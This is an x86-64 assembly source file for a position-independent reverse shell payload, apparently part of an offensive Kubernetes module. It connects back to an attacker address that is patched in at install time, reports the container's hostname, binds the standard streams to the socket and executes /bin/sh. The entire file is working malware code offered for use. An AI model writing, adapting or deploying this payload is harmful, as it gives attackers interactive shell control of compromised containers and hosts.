/*
 * revshell.S -- position-independent reverse shell payload for pcx k8s module
 *
 * Sentinels patched at install time:
 *   0x12345678  IPv4 (network order as little-endian imm)
 *   0xA55A      TCP port (network order as little-endian imm16)
 *
 * Connects back, sends 65-byte uname nodename (container label), dup2s
 * 0/1/2, closes other fds and execs /bin/sh.  alarm(3) bounds connect().
 */
.intel_syntax noprefix
.text
.global _start
_start:
    mov eax, 41
    mov edi, 2
    mov esi, 1
    xor edx, edx
    syscall
    test eax, eax
    js exit_child
    mov r12d, eax

    mov eax, 37
    mov edi, 3
    syscall

    sub rsp, 16
    mov word ptr [rsp], 2
    mov word ptr [rsp + 2], 0xA55A
    mov dword ptr [rsp + 4], 0x12345678
    mov qword ptr [rsp + 8], 0
    mov eax, 42
    mov edi, r12d
    mov rsi, rsp
    mov edx, 16
    syscall
    test eax, eax
    jnz exit_child

    mov eax, 37
    xor edi, edi
    syscall

    sub rsp, 400
    mov eax, 63
    mov rdi, rsp
    syscall
    mov eax, 1
    mov edi, r12d
    lea rsi, [rsp + 65]
    mov edx, 65
    syscall

    mov eax, 33
    mov edi, r12d
    xor esi, esi
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 1
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 2
    syscall

    mov eax, 436
    mov edi, 3
    mov esi, 0xffffffff
    xor edx, edx
    syscall

    xor edx, edx
    push rdx
    movabs rbx, 0x0068732f6e69622f
    push rbx
    mov rdi, rsp
    push rdx
    push rdi
    mov rsi, rsp
    mov eax, 59
    syscall

exit_child:
    mov eax, 231
    xor edi, edi
    syscall
